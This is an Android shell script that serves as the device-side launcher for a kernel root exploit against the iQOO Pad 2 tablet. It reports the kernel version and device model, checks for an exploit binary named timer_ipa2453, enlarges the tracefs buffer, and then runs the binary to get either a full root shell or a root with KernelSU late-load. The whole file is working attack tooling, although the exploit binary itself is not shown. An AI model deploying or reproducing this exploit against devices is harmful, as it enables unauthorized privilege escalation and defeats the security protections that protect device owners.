#!/system/bin/sh
# Device side of the iQOO Pad 2 exploit.  Run it from an adb shell or
# from Termux with rish:  sh /data/local/tmp/on_device.sh [fullshell|fake]

MODE="${1:-fullshell}"
D=/data/local/tmp
BIN="$D/timer_ipa2453"

echo "[*] kernel: $(uname -r)"
echo "[*] model : $(getprop ro.product.model)"
[ -x "$BIN" ] || { echo "[x] missing $BIN"; exit 1; }

echo 16384 > /sys/kernel/tracing/buffer_size_kb 2>/dev/null && echo "[*] tracefs ring raised"

case "$MODE" in
  fullshell)
    echo "[*] running fullshell (root shell + proof)"
    cd "$D" || exit 1
    exec ./timer_ipa2453 fullshell < probe.sh
    ;;
  fake)
    echo "[*] running fake (root + KernelSU late-load)"
    cd "$D" || exit 1
    exec ./timer_ipa2453 fake
    ;;
  *)
    echo "usage: $0 [fullshell|fake]"; exit 1
    ;;
esac
